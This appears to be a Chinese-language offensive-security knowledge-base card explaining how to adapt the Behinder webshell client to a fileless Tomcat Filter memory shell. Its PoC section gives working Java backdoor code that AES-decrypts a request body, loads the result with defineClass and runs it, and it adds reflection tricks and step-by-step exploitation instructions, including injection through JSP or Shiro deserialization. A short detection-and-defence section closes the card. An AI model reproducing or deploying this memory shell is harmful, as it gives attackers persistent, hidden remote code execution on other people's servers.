---
id: web-java-component-tomcat-behinder-filter-memshell-protocol-adapter
title: 冰蝎协议适配 Tomcat Filter 内存马：反编译改造 payload，用 fuck(ServletRequest,ServletResponse) 显式入口替代 equals(PageContext)
type: scenario
domain: web
path: web/java/component/tomcat
technique: behinder-filter-memshell-protocol-adapter
tags:
- java
- tomcat
- memshell
- filter
- behinder
- webshell
- defineclass
- reflection
- aes
- no-file
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1005
  verified_at: '2026-11-22T03:44:27+08:00'
  notes: 已对照原文与6/10关键图核对(03/04/05/06/08/09)：payload.java equals强转PageContext、Encrypt用Session.getAttribute("u")+AES/ECB/PKCS5Padding(图03)、Response protected Request字段(图04)、图05 ResponseFacade.response.request.getSession()取SessionFacade、图06 响应对象已被回收异常栈(ResponseFacade.isCommitted)、图08/09 冰蝎2.0.1连接任意URL成功，与卡片逐项吻合；fuck(ServletRequest,ServletResponse)显式入口替代equals为原文方法二，PoC与原文代码一致；dedup top候选shiro桥接卡(cosine0.91)为不改客户端+HashMap伪造pageContext路线，本卡为反编译改造客户端路线，force理由成立；未声明受影响版本不设affected_versions；无来源泄漏；其余图(01/02/07/10)为环境/界面/二维码按预算策略性未读
url: /docs/web/java/component/tomcat/web-java-component-tomcat-behinder-filter-memshell-protocol-adapter/
draft: false
kb_aliases:
- 冰蝎 Filter 内存马
- 冰蝎适配无文件 webshell
- Filter 型内存马 冰蝎
- ResponseFacade 反射取 Session
- 冰蝎 payload 改造
- fuck 方法入口
---

## 一句话结论

冰蝎默认 payload 以 `equals(Object)` 接收 `PageContext` 并从中取 Request/Response/Session，而 Tomcat Filter 型内存马只有 `doFilter(request, response, chain)` 没有 PageContext；通过反编译冰蝎、从 `ResponseFacade.response`（`org.apache.catalina.connector.Response`）反射取 Request/Session，或更稳妥地给 payload 增加 `fuck(ServletRequest, ServletResponse)` 显式入口并用反射调用，即可让原版冰蝎客户端连接 Filter 无文件内存马并保留其完整功能。

## 原理

- **冰蝎协议依赖 PageContext**：冰蝎向服务端上传 AES 加密的 payload class 字节码，服务端 `ClassLoader#defineClass` 加载并 `newInstance` 后调用 `equals(Object)`；该方法把参数强转为 `PageContext`，再执行 `this.Session = page.getSession(); this.Response = page.getResponse(); this.Request = page.getRequest();`。之后的命令执行、文件管理、基本信息等 payload 全部依赖这三个对象；加密密钥来自 `Session.getAttribute("u")` 或请求参数，算法 `AES/ECB/PKCS5Padding`。
- **Filter 场景的缺口**：Filter 的 `doFilter` 只有 `ServletRequest`/`ServletResponse`/`FilterChain`，没有 `PageContext`；直接 `equals(response)` 会在强转时失败或导致后续取 Session 异常。
- **方法一：从 ResponseFacade 间接取对象**：Tomcat 中 Filter 收到的 response 实际是 `org.apache.catalina.connector.ResponseFacade`，其私有字段 `response` 为 `org.apache.catalina.connector.Response`（源码中也有 `protected Request request` 字段），可通过反射拿到内部 Response，再 `resp.getRequest()` 得到 Request、`getSession()` 得到 Session：
  ```java
  Field responseField = ResponseFacade.class.getDeclaredField("response");
  responseField.setAccessible(true);
  org.apache.catalina.connector.Response resp =
      (Response) responseField.get((ResponseFacade) response);
  ServletRequest request = resp.getRequest();
  HttpSession session = resp.getRequest().getSession();
  ```
  随后逐个修改 `payload.java` 中各 payload 的 request/response/session 获取逻辑并重新打包。该路径存在坑：在 Filter 内对 facade 取 Session 可能抛出 `java.lang.IllegalStateException: 响应对象已被回收，不再与此外观关联`（`ResponseFacade.isCommitted` 链路），导致 payload 执行不稳定。
- **方法二：新增显式入口方法（推荐）**：不再依赖 `equals(PageContext)`，在 payload 基类中新增
  ```java
  public boolean fuck(ServletRequest request, ServletResponse response)
  ```
  并在其中把传入的 request/response 赋给 `this.Request`/`this.Response`（Session 从 request 取），各功能 payload 改用这两个字段。内存马侧加载类后反射调用该方法：
  ```java
  Object a = evilClass.newInstance();
  Method b = evilClass.getDeclaredMethod("fuck", ServletRequest.class, ServletResponse.class);
  b.invoke(a, request, response);
  ```
  直接把 Filter 自身的 request/response 传入，绕开 ResponseFacade 回收问题，原文实测可稳定连接。
- **内存马侧协议入口**：Filter 判断请求携带密钥参数 `u` 时，用 `u` 的字节构造 `SecretKeySpec(..., "AES")`，`Cipher.getInstance("AES")` 以解密模式（`init(2, ...)`）解 Base64 请求体，得到 class 字节码后交给自定义 ClassLoader `U`（内部 `defineClass`）加载，实例化并调用入口方法；异常时静默 `chain.doFilter(request, response)`，保持正常页面行为。
- **为什么可行**：冰蝎客户端只关心"请求体 AES 密文 → 响应密文"这一协议层；服务端只要能解密出 class、加载执行并把结果写回 response，就能复用其全部功能。改造点在服务端 payload 的上下文获取方式，不在客户端协议本身。

## 触发条件

1. 目标为 Tomcat（依赖 `org.apache.catalina.connector.ResponseFacade`/`Response` 类），攻击者已能向 Web 应用注入 Filter 型内存马（JSP 马、Shiro 反序列化、表达式注入等）。
2. 内存马 Filter 能读取请求参数/请求体中的 AES 密钥并解密 class 字节码，且目标允许 `ClassLoader#defineClass`。
3. 使用改造后的冰蝎客户端（密钥与内存马约定一致）连接；URL 可填任意被 Filter 匹配的路径。
4. 目标未启用 RASP/Agent 拦截 defineClass、动态 Filter 或异常类加载行为。

## 利用步骤

1. 反编译冰蝎客户端：创建 Maven 工程，引入其依赖 jar，在 IDEA 中反编译 class 到项目，入口 `ui.Starter`，确认可运行。
2. 分析 `payload.java`：确认 `equals(PageContext)` 中取 Session/Response/Request，以及 `Encrypt` 使用 `Session.getAttribute("u")` + AES/ECB/PKCS5Padding。
3. 选择适配方式：
   - 方式一：反射 `ResponseFacade.response` → `Response.getRequest()` 取 Request/Session，改写各 payload 的上下文获取；注意 `响应对象已被回收` 异常。
   - 方式二（推荐）：给 payload 增加 `fuck(ServletRequest, ServletResponse)` 方法并用传入对象初始化，内存马侧反射调用。
4. 编写 Filter 内存马：命中密钥参数 `u` 时 AES 解密请求体 → `defineClass` → `newInstance` → 反射调用 `fuck(request, response)` 或 `equals(...)`，失败则 `chain.doFilter`。
5. 通过 JSP 或 Shiro 反序列化把 Filter 注册进 Tomcat（参考现有 Filter 内存马注册卡），访问正常页面确认业务不受影响。
6. 冰蝎新建连接，URL 填任意路径、密码/密钥与内存马一致，执行基本信息、命令、文件管理等操作验证。

## PoC

内存马 Filter 核心（方式二）：

```java
try {
    if (u != null) {
        Cipher c = Cipher.getInstance("AES");
        c.init(2, new SecretKeySpec((u + "").getBytes(), "AES"));
        byte[] evilClassBytes = c.doFinal(
            new sun.misc.BASE64Decoder().decodeBuffer(request.getReader().readLine()));
        Class evilClass = new U(this.getClass().getClassLoader()).g(evilClassBytes);
        Object a = evilClass.newInstance();
        Method b = evilClass.getDeclaredMethod("fuck", ServletRequest.class, ServletResponse.class);
        b.invoke(a, request, response);
        return;
    }
} catch (Exception e) {
}
chain.doFilter(request, response);
```

方式一的上下文获取：

```java
Field responseField = ResponseFacade.class.getDeclaredField("response");
responseField.setAccessible(true);
org.apache.catalina.connector.Response resp =
    (Response) responseField.get((ResponseFacade) response);
ServletRequest request = resp.getRequest();
HttpSession session = resp.getRequest().getSession();
```

改造后的冰蝎连接任意 URL（如 `http://target:8080/app/adsfafd`）即可读取基本信息、执行命令；正常访问站点不受影响。

## 变体与关联

- 其他内存马形态：Servlet/Listener/Valve 型内存马同样没有 PageContext，可复用"显式入口方法 + 直接传 request/response"的适配思路；Godzilla 的 FilterShell 则用 `equals(pageContext)` + 伪造 Map 的另一条路线，见 [[web-java-component-tomcat-godzilla-filtershell-memshell]]。
- Filter 注册本身见 [[web-java-component-tomcat-dynamic-filter-memshell]]（StandardContext.addFilterDef/addFilterMapBefore/filterStart）；本卡只解决"注册后如何用冰蝎协议驱动"。
- 若目标提供 `PageContext`（JSP 场景），无需改造，冰蝎原生 payload 直接可用；本场景的改造仅针对 Filter/Servlet 等无 PageContext 上下文。
- 变体：把 `fuck` 换成任意签名固定的方法名/参数（如 `run(ServletRequest,ServletResponse)`），客户端侧只需保持同样的 class 上传协议；也可让 payload 实现统一的 `Shell` 接口以减少逐类修改。
- 边界：Tomcat 10+ 为 `jakarta.servlet` 命名空间，payload 与 Filter 需按目标 API 重新编译；JDK 高版本移除 `sun.misc.BASE64Decoder` 时需替换为 `java.util.Base64`。

## 检测与防御

- 运行时检测：`StandardContext.filterDefs/filterMaps/filterConfigs` 出现非业务 Filter（尤其 `/*` 映射）；`ClassLoader#defineClass` 定义无 CodeSource 的类；Filter 内出现 `ResponseFacade.response` 反射、`getDeclaredMethod("fuck", ...)`、AES 解密请求体等特征。
- 流量检测：任意 URL（包括不存在的路径）收到带密钥参数 `u`、请求体为 Base64 密文的 POST，响应返回 Base64 密文；同一站点正常页面行为不变但存在异常密文交互。
- 防御：修复 JSP 上传/反序列化/表达式注入入口；部署 RASP/Java Agent 监控 defineClass 与动态 Filter 注册；对 `ResponseFacade` 反射访问与异常类加载告警；重启 Tomcat 清除内存马并复查持久化入口。
- 排查：用 arthas/java-memshell-scanner 枚举 Filter 链，核对 filterName/filterClass 来源；检查 web.xml/注解之外运行期新增的 Filter。
